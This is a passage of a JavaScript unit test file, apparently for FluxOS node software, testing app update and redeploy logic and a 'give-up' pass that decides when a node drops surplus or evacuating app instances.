      const first = { ...web, name: 'db', ports: ['31001'] };
      const mounting = { ...web, containerData: '/data|0:/db' };
      const touched = (stub) => stub.getCalls().map((call) => call.args[1]);

      it('rebuilds a component that mounts the position a renamed component now takes', async () => {
        update(v8([first, mounting], 'oldhash'), v8([{ ...first, name: 'pg' }, mounting], 'newhash'));

        await updateInstalledApps();

        expect(touched(softUninstallComponent), 'web still mounts the dropped component').to.deep.equal(['fluxweb_myapp']);
        sinon.assert.calledOnceWithMatch(hardUninstallComponent, 'myapp', 'fluxdb_myapp');
        sinon.assert.calledOnceWithMatch(registerAppLocally, sinon.match.any, sinon.match({ name: 'pg' }));
        expect(updated()[0]).to.deep.include({ added: ['pg'], dropped: ['db'], replaced: ['web'] });
      });

      it('leaves a component that mounts one whose volume is resized, as the volume it mounts is the same', async () => {
        update(v8([first, mounting], 'oldhash'), v8([{ ...first, hdd: 10 }, mounting], 'newhash'));

        await updateInstalledApps();

        expect(touched(hardUninstallComponent)).to.deep.equal([]);
        expect(touched(softUninstallComponent)).to.deep.equal(['fluxdb_myapp']);
      });

      it('leaves a component that mounts one replaced on its own volume', async () => {
        update(v8([first, mounting], 'oldhash'), v8([{ ...first, repotag: 'nginx:2.0' }, mounting], 'newhash'));

        await updateInstalledApps();

        expect(touched(softUninstallComponent)).to.deep.equal(['fluxdb_myapp']);
      });

      it('leaves the app as it was when its new specification is not admitted', async () => {
        update(v8([web], 'oldhash'), v8([web, db], 'newhash'));
        appInstaller.checkAppRequirements.rejects(new Error('Insufficient RAM'));

        await updateInstalledApps();

        sinon.assert.notCalled(replaceRow);
        sinon.assert.notCalled(registerAppLocally);
        sinon.assert.notCalled(hardUninstallComponent);
        sinon.assert.notCalled(removeAppLocally);
      });

      it('hands the app to the reconciler, removing nothing, when a component it adds does not install', async () => {
        update(v8([web], 'oldhash'), v8([web, db], 'newhash'));
        registerAppLocally.resolves(InstallOutcome.FAILED);

        await updateInstalledApps();

        sinon.assert.notCalled(removeAppLocally);
        sinon.assert.notCalled(announceRemoval);
        sinon.assert.calledWith(enqueue, 'db_myapp');
        expect(updated()).to.deep.equal([]);
      });
    });

    it('does not uninstall an app whose redeploy stops on a database that does not answer', async () => {
      sinon.stub(appUninstaller, 'softUninstallComponent').resolves();
      const removeAppLocally = sinon.stub(appUninstaller, 'removeAppLocally').resolves();
      sinon.stub(dbHelper, 'replaceOneInDatabase').rejects(new MongoNetworkTimeoutError('connection timed out'));
      sinon.stub(appReconciler, 'componentIdsOf').resolves(['web_myapp', 'db_myapp']);
      const enqueue = sinon.stub(appReconciler, 'enqueue');
      // The update took web down; db runs on, with whatever backoff it has earned.
      sinon.stub(appsRuntimeState, 'isRemovedByFluxOs').callsFake(async (identifier) => identifier === 'web_myapp');
      const clearLadder = sinon.stub(appsRuntimeState, 'clearRestartLadder').resolves();

      await updateInstalledApps();

      sinon.assert.calledWith(enqueue, 'web_myapp');
      sinon.assert.calledWith(enqueue, 'db_myapp');
      sinon.assert.calledOnceWithExactly(clearLadder, 'web_myapp');
      expect(clearLadder.firstCall.calledBefore(enqueue.firstCall)).to.equal(true);

      expect(removeAppLocally.called, 'an app was uninstalled with its data because the database did not answer').to.be.false;
    });

    // The uninstall removes the component's image and closes its ports. Given the
    // new component it removes an image that was never pulled and leaves the old
    // one on disk, and closes ports the old one did not use.
    it('uninstalls the component as it is installed, not as it will be', async () => {
      const softUninstallComponent = sinon.stub(appUninstaller, 'softUninstallComponent').resolves();
      sinon.stub(appUninstaller, 'removeAppLocally').resolves();
      sinon.stub(dbHelper, 'replaceOneInDatabase').rejects(new Error('stop here'));

      await updateInstalledApps();

      sinon.assert.calledOnce(softUninstallComponent);
      expect(softUninstallComponent.firstCall.args[2]).to.include({ repotag: 'nginx:1.0' });
    });

    it('takes a component whose disk changes down keeping its volume, once the volume is known to take the size', async () => {
      const softUninstallComponent = sinon.stub(appUninstaller, 'softUninstallComponent').resolves();
      const hardUninstallComponent = sinon.stub(appUninstaller, 'hardUninstallComponent').resolves();
      sinon.stub(appUninstaller, 'removeAppLocally').resolves();
      sinon.stub(dbHelper, 'replaceOneInDatabase').rejects(new Error('stop here'));
      dbHelper.findOneInDatabase.resolves({ ...newSpec, compose: [{ ...newSpec.compose[0], hdd: 10 }] });

      await updateInstalledApps();

      sinon.assert.calledOnceWithExactly(volumeService.checkResize, 'fluxweb_myapp', 10);
      sinon.assert.calledOnce(softUninstallComponent);
      expect(softUninstallComponent.firstCall.args[2]).to.include({ repotag: 'nginx:1.0', hdd: 5 });
      sinon.assert.callOrder(volumeService.checkResize, softUninstallComponent);
      sinon.assert.notCalled(hardUninstallComponent);
    });

    it('declines an update whose volume cannot take its new size, touching nothing', async () => {
      const softUninstallComponent = sinon.stub(appUninstaller, 'softUninstallComponent').resolves();
      const replaceRow = sinon.stub(dbHelper, 'replaceOneInDatabase').resolves({ acknowledged: true });
      const publish = sinon.spy(fluxEventBus, 'publish');
      volumeService.checkResize.resolves({ fits: false, refusal: 'the volume of fluxweb_myapp holds 4.6 GB, more than fits in 4 GB' });
      dbHelper.findOneInDatabase.resolves({ ...newSpec, compose: [{ ...newSpec.compose[0], hdd: 4 }] });

      await updateInstalledApps();

      sinon.assert.notCalled(softUninstallComponent);
      sinon.assert.notCalled(replaceRow);
      sinon.assert.notCalled(volumeService.resizeVolume);
      sinon.assert.calledWithMatch(publish, 'app:updateDeclined', {
        name: 'myapp', hash: 'newhash', reason: 'the volume of fluxweb_myapp holds 4.6 GB, more than fits in 4 GB',
      });
    });

    // The app's own row still holds its old specification while its components
    // are replaced: counting it would ask the node for room for both.
    it('checks the new specification without counting the app it replaces', async () => {
      sinon.stub(appUninstaller, 'softUninstallComponent').resolves();
      sinon.stub(appUninstaller, 'removeAppLocally').resolves();
      const { checkAppRequirements } = appInstaller;
      sinon.stub(dbHelper, 'replaceOneInDatabase').rejects(new Error('stop here'));

      await updateInstalledApps();

      sinon.assert.calledOnce(checkAppRequirements);
      expect(checkAppRequirements.firstCall.args[4]).to.deep.equal({ replacing: 'myapp' });
    });

    it('tears nothing down and writes nothing when the new specification does not fit', async () => {
      const hardUninstallComponent = sinon.stub(appUninstaller, 'hardUninstallComponent').resolves();
      const softUninstallComponent = sinon.stub(appUninstaller, 'softUninstallComponent').resolves();
      const removeAppLocally = sinon.stub(appUninstaller, 'removeAppLocally').resolves();
      appInstaller.checkAppRequirements.rejects(new Error('Insufficient HDD on Flux Node to spawn an application'));
      const replaceRow = sinon.stub(dbHelper, 'replaceOneInDatabase').resolves({ matchedCount: 1 });
      dbHelper.findOneInDatabase.resolves({ ...newSpec, compose: [{ ...newSpec.compose[0], hdd: 10 }] });

      await updateInstalledApps();

      sinon.assert.notCalled(hardUninstallComponent);
      sinon.assert.notCalled(softUninstallComponent);
      sinon.assert.notCalled(replaceRow);
      sinon.assert.notCalled(removeAppLocally);
    });

    it('never deletes the app\'s row: the new specification replaces it in one write', async () => {
      sinon.stub(appUninstaller, 'softUninstallComponent').resolves();
      sinon.stub(appUninstaller, 'removeAppLocally').resolves();
      const deleteRow = sinon.stub(dbHelper, 'findOneAndDeleteInDatabase').resolves({});
      const replaceRow = sinon.stub(dbHelper, 'replaceOneInDatabase').rejects(new MongoNetworkTimeoutError('connection timed out'));

      await updateInstalledApps();

      expect(replaceRow.called, 'the fixture never reached the row write').to.be.true;
      expect(deleteRow.called, 'the row was deleted, so a failed write leaves the app with none').to.be.false;
    });

    describe('an app upgraded from the old format', () => {
      const oldFormat = {
        version: 3, name: 'myapp', hash: 'oldhash', repotag: 'nginx:1.0', hdd: 5,
      };

      it('is rebuilt from nothing at its new specification', async () => {
        const rebuildApp = sinon.stub(appRebuild, 'rebuildApp').resolves('installed');
        dbHelper.findInDatabase.resolves([oldFormat]);

        await updateInstalledApps();

        sinon.assert.calledOnce(rebuildApp);
        expect(rebuildApp.firstCall.args[0]).to.include({ name: 'myapp', hash: 'newhash', version: 4 });
        // a step of the pass's redeploy of the app
        sinon.assert.calledWith(rebuildApp, sinon.match.any, null, { parent: sinon.match({ key: 'myapp', type: 'redeploy' }) });
      });

      it('lets the pass go on to the next app when its rebuild does not complete', async () => {
        const rebuildApp = sinon.stub(appRebuild, 'rebuildApp').resolves('failed');
        const softUninstallComponent = sinon.stub(appUninstaller, 'softUninstallComponent').resolves();
        sinon.stub(appInstaller, 'installApplicationSoft').resolves();
        sinon.stub(dbHelper, 'replaceOneInDatabase').resolves({ acknowledged: true });
        const other = { ...installedApp, name: 'otherapp' };
        // a query by name answers that app, as the database does
        dbHelper.findInDatabase.callsFake(async (db, collection, query) => [oldFormat, other]
          .filter((app) => !query?.name || app.name === query.name));
        dbHelper.findOneInDatabase.callsFake(async (db, collection, query) => (query.name === 'otherapp'
          ? { ...newSpec, name: 'otherapp' } : newSpec));

        await updateInstalledApps();

        sinon.assert.calledOnce(rebuildApp);
        expect(softUninstallComponent.called, 'the pass stopped at the app whose rebuild failed').to.equal(true);
      });
    });

    it('removes nothing when an update fails for another reason, and asks the reconciler', async () => {
      sinon.stub(appUninstaller, 'softUninstallComponent').resolves();
      const removeAppLocally = sinon.stub(appUninstaller, 'removeAppLocally').resolves();
      sinon.stub(dbHelper, 'replaceOneInDatabase').rejects(new Error('Insufficient RAM'));
      sinon.stub(appReconciler, 'componentIdsOf').resolves(['web_myapp']);
      const enqueue = sinon.stub(appReconciler, 'enqueue');

      await updateInstalledApps();

      sinon.assert.notCalled(removeAppLocally);
      sinon.assert.calledWith(enqueue, 'web_myapp');
    });

    // THE LOCAL ROW IS WHERE EVERY READER TAKES THE APP'S CURRENT SPECIFICATION FROM,
    // and a legacy app's redeploy reaches the installers directly, which create
    // containers only. Left unwritten, the containers run the new specification while the row
    // describes the old one for as long as the app is installed - so the monitor keeps
    // deriving this app's syncthing ignores, and this node keeps reporting it, from a
    // specification that is no longer what it runs.
    it('writes the local row before a legacy app is redeployed', async () => {
      const legacy = {
        version: 3,
        name: 'oldapp',
        hash: 'oldhash',
        owner: '1CbErtneaX2QVyUfwU7JGB7VzvPgrgc3uC',
        repotag: 'nginx:1.0',
        ports: ['31000'],
        domains: [''],
        environmentParameters: [],
        commands: [],
        containerPorts: ['80'],
        containerData: '/data',
        cpu: 0.5,
        ram: 500,
        hdd: 5,
      };
      // Same hdd, so this is the soft branch; the repotag is what makes it a change.
      const updated = { ...legacy, hash: 'newhash', repotag: 'nginx:2.0' };
      dbHelper.findInDatabase.resolves([legacy]);
      dbHelper.findOneInDatabase.resolves(updated);
      const softUninstall = sinon.stub(appUninstaller, 'softUninstallApplication').resolves();
      // eslint-disable-next-line global-require
      const appInstaller = require('../../ZelBack/src/services/appLifecycle/appInstaller');
      const softInstall = sinon.stub(appInstaller, 'installApplicationSoft').resolves();

      await updateInstalledApps();

      sinon.assert.calledWith(
        dbHelper.updateOneInDatabase,
        sinon.match.any,
        sinon.match.any,
        { name: 'oldapp' },
        { $set: updated },
        { upsert: true },
      );
      // Before the rebuild, so a pass reading it mid-redeploy is owed the specification
      // the containers are being built from.
      sinon.assert.callOrder(dbHelper.updateOneInDatabase, softUninstall, softInstall);
    });

    // A REDEPLOY DESTROYS BEFORE IT REBUILDS, and only the rebuild needs the policy:
    // verifyAndPullImage reads the blocked-repository list to judge the image, and the
    // uninstall has already happened by the time it refuses. Only a successful install
    // writes the local row back and nothing reconciles an app without one, so a pass
    // that starts without policy costs this node the app outright.
    //
    // Declined at the door rather than deferred: the scanner runs this again in a few
    // blocks and the app is still obsolete then, so nothing is lost by refusing now.
    it('leaves an obsolete app alone when this node has no policy to judge its image', async () => {
      const softUninstallComponent = sinon.stub(appUninstaller, 'softUninstallComponent').resolves();
      globalState.policyReady = false;

      await updateInstalledApps();

      expect(
        softUninstallComponent.called,
        'the pass tore a component down on a node that could not have reinstalled it',
      ).to.be.false;
    });

    // The canary for the test above: with the same fixture and the gate open the pass
    // DOES tear the component down, so the refusal is the gate acting and not the
    // fixture failing to reach the teardown at all.
    it('tears it down once the node holds policy, so the refusal above is the gate', async () => {
      const softUninstallComponent = sinon.stub(appUninstaller, 'softUninstallComponent').resolves();
      globalState.policyReady = true;

      await updateInstalledApps();

      expect(softUninstallComponent.called, 'the fixture never reaches the teardown').to.be.true;
    });

    // An owner re-pointing a `nodes` list reaches the fleet as a spec change, so
    // this pass is where a node the list no longer names finds out. Tearing the
    // app down first and reading the pin afterwards leaves it with no containers
    // and no local row, and never tells the peers still holding a location for it.
    it('keeps an app the new spec pins to other nodes, for the give-up pass to hand back', async () => {
      const softUninstallComponent = sinon.stub(appUninstaller, 'softUninstallComponent').resolves();
      const removeAppLocally = sinon.stub(appUninstaller, 'removeAppLocally').resolves();
      const published = sinon.spy(fluxEventBus, 'publish');
      // eslint-disable-next-line global-require
      const fluxNetworkHelper = require('../../ZelBack/src/services/fluxNetworkHelper');
      sinon.stub(fluxNetworkHelper, 'getLocalSocketAddress').resolves('192.168.1.5:16127');
      // Both identifiers resolve: a node that cannot form one of them can no longer rule
      // itself out of a pin written in that form, and defers instead of handing back.
      sinon.stub(generalService, 'obtainNodeCollateralInformation').resolves({ txhash: 'bb'.repeat(32), txindex: 0 });
      dbHelper.findOneInDatabase.resolves({ ...newSpec, nodes: ['10.0.0.9:16127'] });

      await updateInstalledApps();

      expect(softUninstallComponent.called, 'the app was torn down to be rebuilt where it may not be').to.be.false;
      sinon.assert.notCalled(removeAppLocally);
      const declined = published.getCalls().filter((call) => call.args[0] === 'app:updateDeclined').map((call) => call.args[1]);
      expect(declined).to.deep.equal([{
        name: installedApp.name, hash: newSpec.hash, reason: 'its specification names other nodes', unrunnable: false,
      }]);
    });

    it('keeps an app whose new spec is enterprise on a node not running ArcaneOS, for the give-up pass to hand back', async () => {
      const softUninstallComponent = sinon.stub(appUninstaller, 'softUninstallComponent').resolves();
      const removeAppLocally = sinon.stub(appUninstaller, 'removeAppLocally').resolves();
      const published = sinon.spy(fluxEventBus, 'publish');
      dbHelper.findOneInDatabase.resolves({
        ...newSpec, version: 8, enterprise: 'sealed', compose: [],
      });

      const outcome = await advancedWorkflows.applyAppUpdate(installedApp.name, { prepareOnly: true });

      expect(outcome).to.deep.equal({ kind: 'declined' });
      expect(softUninstallComponent.called).to.be.false;
      sinon.assert.notCalled(removeAppLocally);
      const declined = published.getCalls().filter((call) => call.args[0] === 'app:updateDeclined').map((call) => call.args[1].reason);
      expect(declined).to.deep.equal(['it is an enterprise app and this node does not run ArcaneOS']);
    });

    // The canary for the test above: the same fixture with the pin naming THIS node
    // redeploys as it always did, so the hand-back is the pin and not the fixture.
    it('redeploys when the same new spec names this node', async () => {
      const softUninstallComponent = sinon.stub(appUninstaller, 'softUninstallComponent').resolves();
      sinon.stub(appUninstaller, 'removeAppLocally').resolves();
      // eslint-disable-next-line global-require
      const fluxNetworkHelper = require('../../ZelBack/src/services/fluxNetworkHelper');
      sinon.stub(fluxNetworkHelper, 'getLocalSocketAddress').resolves('192.168.1.5:16127');
      // Both identifiers resolve: a node that cannot form one of them can no longer rule
      // itself out of a pin written in that form, and defers instead of handing back.
      sinon.stub(generalService, 'obtainNodeCollateralInformation').resolves({ txhash: 'bb'.repeat(32), txindex: 0 });
      dbHelper.findOneInDatabase.resolves({ ...newSpec, nodes: ['192.168.1.5:16127'] });

      await updateInstalledApps();

      expect(softUninstallComponent.called, 'the fixture never reaches the teardown').to.be.true;
    });

    it('tears the component down under the bare app name', async () => {
      const softUninstallComponent = sinon.stub(appUninstaller, 'softUninstallComponent').resolves();

      await updateInstalledApps();

      expect(softUninstallComponent.calledOnce, 'the changed component is redeployed').to.be.true;
      const [appName, appId] = softUninstallComponent.firstCall.args;
      // The callee joins this with the component's own name for the monitoring
      // key, so a joined name here makes it `web_web_myapp`: the stop targets a
      // monitor that does not exist and the live one keeps sampling a container
      // that is being removed.
      expect(appName, 'softUninstallComponent takes the bare app name').to.equal('myapp');
      expect(appId, 'and the component docker id').to.equal('fluxweb_myapp');
    });

    // The node records the new specification before it builds the replacement,
    // so the row cannot say the reinstall is done. The announcement does, once
    // every replaced component is back.
    describe('announcing the replaced components', () => {
      let publish;
      let installApplicationSoft;

      beforeEach(() => {
        sinon.stub(appUninstaller, 'softUninstallComponent').resolves();
        sinon.stub(appUninstaller, 'removeAppLocally').resolves();
        sinon.stub(dbHelper, 'replaceOneInDatabase').resolves({ acknowledged: true });
        installApplicationSoft = sinon.stub(appInstaller, 'installApplicationSoft').resolves();
        sinon.stub(appNetworkLinker, 'checkAppNetworkRequirements').resolves();
        sinon.stub(registryManager, 'getApplicationSpecifications').resolves(newSpec);
        sinon.stub(volumeService, 'ensureMountPathsExist').resolves();
        sinon.stub(appInspector, 'startAppMonitoring');
        sinon.stub(dockerServiceModule, 'appDockerRestart').resolves();
        sinon.stub(appsRuntimeState, 'requestRestart').resolves();
        sinon.stub(appReconciler, 'applyIntent').callsFake(async (identifier, mutate) => {
          await mutate();
          return true;
        });
        publish = sinon.spy(fluxEventBus, 'publish');
      });

      const redeployedEvents = () => publish.getCalls().filter((c) => c.args[0] === 'app:componentRedeployed');

      it('announces each replaced component once the app is back', async () => {
        await updateInstalledApps();

        const events = redeployedEvents();
        expect(events, 'one announcement for the one replaced component').to.have.lengthOf(1);
        expect(events[0].args[1]).to.deep.equal({
          name: 'myapp', component: 'web', identifier: 'web_myapp', hard: false,
        });
        expect(events[0].calledAfter(installApplicationSoft.lastCall), 'announced once it is back').to.equal(true);
      });

      it('announces nothing when a component does not come back', async () => {
        installApplicationSoft.rejects(new Error('image pull failed'));

        await updateInstalledApps();

        expect(installApplicationSoft.called, 'the fixture reached the reinstall').to.equal(true);
        expect(redeployedEvents()).to.have.lengthOf(0);
      });
    });
  });

  // Note: verifyAppUpdateParameters, getPeerAppsInstallingErrorMessages, and
  // stopSyncthingApp are complex integration functions or HTTP request handlers
  // that require extensive mocking of database connections, HTTP requests, and
  // external services. These should be tested in integration tests rather than
  // unit tests. masterSlaveApps is included above with basic tests, but full
  // integration testing is recommended for comprehensive coverage of the
  // master-slave coordination logic.
});

describe('giving up an app: one pass, two reasons, one safety gate', function () {
  // Every escalation test here drives the give-up pass ten to forty times to walk
  // a counter, which does not fit mocha's 2000ms default and never did - they sat
  // just under it, and any test added to this file pushed one over. A timeout
  // mid-loop also leaves the module's refusal counter part-way, so the test after
  // it fails on a count it did not make.
  this.timeout(20000);

  const generalService = require('../../ZelBack/src/services/generalService');
  const fluxNetworkHelper = require('../../ZelBack/src/services/fluxNetworkHelper');
  const registryManager = require('../../ZelBack/src/services/appDatabase/registryManager');
  const appUninstaller = require('../../ZelBack/src/services/appLifecycle/appUninstaller');
  const evacuationSafety = require('../../ZelBack/src/services/appLifecycle/appEvacuationSafety');
  const residentialNodeDosService = require('../../ZelBack/src/services/residentialNodeDosService');

  const LOCAL = '1.2.3.4:16127';
  const OWN_KEY = 'key-own';
  // each holder signs with a key of its own; a holder is its collateral
  const holding = (key) => ({
    collateral: `tx-${key}:0`, key, ip: `${key}:16127`, expireAt: new Date(4e12),
  });
  const HOLDERS = [OWN_KEY, 'key-b', 'key-c'].map(holding);
  const OWN = { collateral: `tx-${OWN_KEY}:0`, key: OWN_KEY };
  const holderOf = (key) => HOLDERS.find((holder) => holder.key === key);
  // What a give-up pass judges an evacuation turn on, for a direct call.
  const TURN = { holders: HOLDERS, own: OWN, pass: { timeMs: 1700000000000, previousTimeMs: 1700000000000 - 1320000 } };

  function locations(...ips) {
    return ips.map((ip, index) => ({ ip, runningSince: new Date(1700000000000 + index) }));
  }

  function installed(...names) {
    return names.map((name) => ({ name, instances: 3 }));
  }

  beforeEach(() => {
    // Docker as a node with no app containers answers.
    sinon.stub(Dockerode.prototype, 'listContainers').resolves([]);
    sinon.stub(generalService, 'checkSynced').resolves(true);
    sinon.stub(fluxNetworkHelper, 'getLocalSocketAddress').resolves(LOCAL);
    sinon.stub(appUninstaller, 'removeAppLocally').resolves(RemovalOutcome.REMOVED);
    sinon.stub(registryManager, 'appLocation');
    sinon.stub(registryManager, 'getApplicationGlobalSpecifications').resolves({ name: 'a', version: 8 });
    sinon.stub(evacuationSafety, 'canSafelyRemoveApp').resolves({ safe: true, reason: 'peer holds it' });
    sinon.stub(residentialNodeDosService, 'isEvacuating').returns(false);
    sinon.stub(residentialNodeDosService, 'mayEvacuateApp').returns({ ok: true, reason: 'ready' });
    sinon.stub(residentialNodeDosService, 'noteEvacuated');
    sinon.stub(registryManager, 'signedHoldersOf').resolves(HOLDERS);
    sinon.stub(fluxNetworkHelper, 'getFluxNodePublicKey').resolves(OWN_KEY);
    sinon.stub(generalService, 'obtainNodeCollateralInformation').resolves({ txhash: `tx-${OWN_KEY}`, txindex: 0 });
    // The chain still below the next pass, so a decided removal goes ahead.
    sinon.stub(daemonServiceUtils, 'executeCall')
      .withArgs('getBlockCount').resolves({ status: 'success', data: GIVE_UP_PASS.height + 1 });
    // Every peer here predates the identity endpoint, and is read unsigned.
    sinon.stub(peerIdentityService, 'askSigned').resolves({
      verdict: peerIdentityService.IdentityVerdict.UNVERIFIABLE, status: 404, data: null, mayReadUnsigned: true,
    });

    const db = { db: () => ({}) };
    sinon.stub(dbHelper, 'databaseConnection').returns(db);
    sinon.stub(dbHelper, 'findInDatabase').resolves(installed('appone'));
  });

  afterEach(() => {
    sinon.restore();
  });

  describe('reasonToGiveUpApp', () => {
    it('names SURPLUS when this node holds the junior of too many instances', async () => {
      // Three running against an instance count of two, and this node started
      // last, so it is the one that stands aside.
      const decision = await advancedWorkflows.reasonToGiveUpApp(
        { name: 'a', instances: 2 },
        locations('5.6.7.8:16127', '9.9.9.9:16127', LOCAL),
        LOCAL,
      );

      expect(decision.giveUp).to.equal(true);
      expect(decision.reason).to.equal(advancedWorkflows.GiveUpReason.SURPLUS);
    });

    it('does not name SURPLUS when this node holds a senior instance', async () => {
      const decision = await advancedWorkflows.reasonToGiveUpApp(
        { name: 'a', instances: 2 },
        locations(LOCAL, '5.6.7.8:16127', '9.9.9.9:16127'),
        LOCAL,
      );

      expect(decision.giveUp).to.equal(false);
    });

    it('names nothing when the app is at its instance count and the node is not evacuating', async () => {
      const decision = await advancedWorkflows.reasonToGiveUpApp(
        { name: 'a', instances: 2 },
        locations(LOCAL, '5.6.7.8:16127'),
        LOCAL,
      );

      expect(decision.giveUp).to.equal(false);
      expect(decision.reason).to.equal(advancedWorkflows.GiveUpReason.NONE);
    });

    it('names EVACUATION when the node is evacuating and this app\'s turn has come', async () => {
      residentialNodeDosService.isEvacuating.returns(true);

      const decision = await advancedWorkflows.reasonToGiveUpApp(
        { name: 'a', instances: 2 },
        locations(LOCAL, '5.6.7.8:16127'),
        LOCAL,
        { turn: TURN },
      );

      expect(decision.giveUp).to.equal(true);
      expect(decision.reason).to.equal(advancedWorkflows.GiveUpReason.EVACUATION);
    });

    it('defers to the pacing when the app\'s turn has not come', async () => {
      residentialNodeDosService.isEvacuating.returns(true);
      residentialNodeDosService.mayEvacuateApp.returns({ ok: false, reason: 'its turn is in 20m' });

      const decision = await advancedWorkflows.reasonToGiveUpApp(
        { name: 'a', instances: 2 },
        locations(LOCAL, '5.6.7.8:16127'),
        LOCAL,
        { turn: TURN },
      );

      expect(decision.giveUp).to.equal(false);
      expect(decision.detail).to.contain('20m');
    });

    // A g: app: one component runs on a single node at a time and writes to the
    // volume. `w_a` is what the election keys on and what the container is named.
    const withWriter = { name: 'a', instances: 2, version: 8, compose: [{ name: 'w', containerData: 'g:/data' }] };
    const writerAppId = require('../../ZelBack/src/services/dockerService').getAppIdentifier('w_a');

    // The peer probe. A status IS an answer - the peer is alive and merely
    // cannot say - so it reads as "cannot be ruled out", never as clearance.
    const newestSays = ({ held = null, status = null }) => sinon.stub(axios, 'get').callsFake((url) => {
      if (status) return Promise.reject(Object.assign(new Error(`status ${status}`), { response: { status } }));
      if (url.includes('/apps/heldcomponents')) return Promise.resolve({ data: { data: held } });
      return Promise.resolve({ data: { data: [] } });
    });

    it('leaves the newest copy alone when it is the one writing', async () => {
      // "The newest stands aside" stands in for "the least valuable copy stands
      // aside". The writer is the most valuable copy there is, so the stand-in
      // is backwards here and the node stays.
      const decision = await advancedWorkflows.reasonToGiveUpApp(
        withWriter,
        locations('5.6.7.8:16127', '9.9.9.9:16127', LOCAL),
        LOCAL,
        { isComponentRunningLocally: sinon.stub().resolves(true), liveness: {} },
      );

      expect(decision.giveUp).to.equal(false);
      expect(decision.reason).to.equal(advancedWorkflows.GiveUpReason.SURPLUS);
      expect(decision.detail).to.contain('w_a');
    });

    it('reaches the evacuation gate when the newest copy holding the writer is draining', async () => {
      // The surplus answer here is "stay", and returning it ends the pass - so
      // an evacuating node never got asked whether it should hand the app back.
      // It is the same asymmetry the second-newest branch below was fixed for:
      // the surplus verdict is carried out to the gate, not returned past it.
      // Left as a return, a draining node that happens to be the newest copy of
      // an over-served app AND runs its writer stalls on that app indefinitely,
      // when the gate would have stood it down and let it leave.
      residentialNodeDosService.isEvacuating.returns(true);

      const decision = await advancedWorkflows.reasonToGiveUpApp(
        withWriter,
        locations('5.6.7.8:16127', '9.9.9.9:16127', LOCAL),
        LOCAL,
        { isComponentRunningLocally: sinon.stub().resolves(true), liveness: {}, turn: TURN },
      );

      expect(decision.reason).to.equal(advancedWorkflows.GiveUpReason.EVACUATION);
      expect(decision.giveUp).to.equal(true);
    });

    it('still trims the newest copy when it is not the one writing', async () => {
      const decision = await advancedWorkflows.reasonToGiveUpApp(
        withWriter,
        locations('5.6.7.8:16127', '9.9.9.9:16127', LOCAL),
        LOCAL,
        { isComponentRunningLocally: sinon.stub().resolves(false), liveness: {} },
      );

      expect(decision.giveUp).to.equal(true);
      expect(decision.reason).to.equal(advancedWorkflows.GiveUpReason.SURPLUS);
    });

    // An app with more than one g: component is written by the node that runs
    // any of them: its primary runs them together.
    describe('an app with more than one g: component', () => {
      const twoWriters = {
        name: 'a', instances: 2, version: 8, compose: [{ name: 'w', containerData: 'g:/data' }, { name: 'v', containerData: 'g:/srv' }],
      };
      const runsOnly = (identifier) => sinon.stub().callsFake(async (each) => each === identifier);

      it('leaves the newest copy alone when it runs only a later g: component', async () => {
        const decision = await advancedWorkflows.reasonToGiveUpApp(
          twoWriters,
          locations('5.6.7.8:16127', '9.9.9.9:16127', LOCAL),
          LOCAL,
          { isComponentRunningLocally: runsOnly('v_a'), liveness: {} },
        );

        expect(decision.giveUp).to.equal(false);
        expect(decision.reason).to.equal(advancedWorkflows.GiveUpReason.SURPLUS);
      });

      // Canary for the test above: the same newest copy running none of them trims.
      it('trims the newest copy when it runs none of them', async () => {
        const decision = await advancedWorkflows.reasonToGiveUpApp(
          twoWriters,
          locations('5.6.7.8:16127', '9.9.9.9:16127', LOCAL),
          LOCAL,
          { isComponentRunningLocally: runsOnly('other_a'), liveness: {} },
        );

        expect(decision.giveUp).to.equal(true);
      });

      it('trims the second-newest once the newest confirms it holds a later g: component', async () => {
        newestSays({ held: [dockerServiceModule.getAppIdentifier('v_a')] });

        const decision = await advancedWorkflows.reasonToGiveUpApp(
          twoWriters,
          locations('5.6.7.8:16127', LOCAL, '9.9.9.9:16127'),
          LOCAL,
          { isComponentRunningLocally: sinon.stub().resolves(false), liveness: {} },
        );

        expect(decision.giveUp).to.equal(true);
      });
    });

    it('trims the second-newest once the newest confirms it holds the writer', async () => {
      newestSays({ held: [writerAppId] });

      // LOCAL is second of three here: 9.9.9.9 started last.
      const decision = await advancedWorkflows.reasonToGiveUpApp(
        withWriter,
        locations('5.6.7.8:16127', LOCAL, '9.9.9.9:16127'),
        LOCAL,
        { isComponentRunningLocally: sinon.stub().resolves(false), liveness: {} },
      );

      expect(decision.giveUp).to.equal(true);
      expect(decision.reason).to.equal(advancedWorkflows.GiveUpReason.SURPLUS);
      expect(decision.detail).to.contain('w_a');
    });

    it('does not trim the second-newest when the newest cannot be ruled out', async () => {
      // THE ONE THAT MATTERS. Every node ranks the same shared order, but "who
      // is writing" is each node's own reading, and FDM lags it. A second node
      // acting on anything less than a positive confirmation is how two copies
      // leave at once. Alive-and-cannot-say must read as "do nothing".
      newestSays({ status: 500 });

      const decision = await advancedWorkflows.reasonToGiveUpApp(
        withWriter,
        locations('5.6.7.8:16127', LOCAL, '9.9.9.9:16127'),
        LOCAL,
        { isComponentRunningLocally: sinon.stub().resolves(false), liveness: {} },
      );

      expect(decision.giveUp).to.equal(false);
      // AND IT SAYS SO. Declining is a decision, and it used to be reported as
      // NONE - the same thing the pass reports for an app with no surplus at
      // all. The one observation that would catch this rule failing open then
      // read identically to a quiet pass over a healthy app.
      expect(decision.reason).to.equal(advancedWorkflows.GiveUpReason.SURPLUS);
      expect(decision.code).to.equal('WRITER_UNCONFIRMED');
    });

    it('reports NONE rather than a declined surplus when there is no surplus', async () => {
      // The contrast that gives the assertion above its meaning. Same node, same
      // app, one fewer holder: there is nothing to trim, so there is nothing
      // declined either, and no peer is asked.
      const probe = sinon.stub(axios, 'get').rejects(new Error('no peer should be probed'));

      const decision = await advancedWorkflows.reasonToGiveUpApp(
        withWriter,
        locations('5.6.7.8:16127', LOCAL),
        LOCAL,
        { isComponentRunningLocally: sinon.stub().resolves(false), liveness: {} },
      );

      expect(decision.giveUp).to.equal(false);
      expect(decision.reason).to.equal(advancedWorkflows.GiveUpReason.NONE);
      expect(decision.code).to.equal(undefined);
      sinon.assert.notCalled(probe);
    });

    it('does not trim the second-newest when the newest says it is not writing', async () => {
      // Then the newest is an ordinary surplus copy and trims itself. Two nodes
      // acting on that same fact is exactly what must not happen.
      newestSays({ held: [] });

      const decision = await advancedWorkflows.reasonToGiveUpApp(
        withWriter,
        locations('5.6.7.8:16127', LOCAL, '9.9.9.9:16127'),
        LOCAL,
        { isComponentRunningLocally: sinon.stub().resolves(false), liveness: {} },
      );

